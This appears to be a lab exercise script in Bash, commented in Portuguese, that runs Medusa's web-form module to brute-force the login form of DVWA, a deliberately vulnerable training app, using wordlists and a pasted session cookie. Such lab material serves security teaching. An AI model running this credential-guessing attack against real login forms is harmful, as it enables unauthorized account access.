#!/usr/bin/env bash
# ==============================================================================
# 03_dvwa_web_form.sh - Automação de força bruta em formulário Web (DVWA)
# Uso: ./03_dvwa_web_form.sh <IP_ALVO> <PHPSESSID>
# Exemplo: ./03_dvwa_web_form.sh 192.168.56.102 abc123def456
#
# Pré-requisito no DVWA (nível Low):
# 1. Faça login no DVWA (admin / password) e defina DVWA Security para "low".
# 2. Copie o valor do cookie PHPSESSID nas DevTools do navegador (F12 -> Storage/Cookies).
# ==============================================================================
set -euo pipefail

TARGET_IP="${1:-}"
PHPSESSID="${2:-}"
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO_ROOT="$(dirname "$SCRIPT_DIR")"
USERS_FILE="$REPO_ROOT/wordlists/users.txt"
PASS_FILE="$REPO_ROOT/wordlists/passwords.txt"

if [[ -z "$TARGET_IP" || -z "$PHPSESSID" ]]; then
  echo "Uso: $0 <IP_ALVO> <PHPSESSID>"
  echo "Exemplo: $0 192.168.56.102 9a8b7c6d5e4f3a2b1c"
  exit 1
fi

echo "[*] Executando ataque ao formulário de login/brute do DVWA em $TARGET_IP..."

# Módulo web-form:
# FORM: caminho do formulário após o host
# FORM-DATA: parâmetros GET/POST (no DVWA /vulnerabilities/brute/ usa GET ou POST conforme versão)
# DENY-SIGNAL: texto retornado na resposta quando o login falha
medusa -h "$TARGET_IP" \
  -U "$USERS_FILE" \
  -P "$PASS_FILE" \
  -M web-form \
  -m FORM:"dvwa/vulnerabilities/brute/" \
  -m FORM-DATA:"GET?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect." \
  -m CUSTOM-HEADER:"Cookie: PHPSESSID=${PHPSESSID}; security=low" \
  -t 4 -f
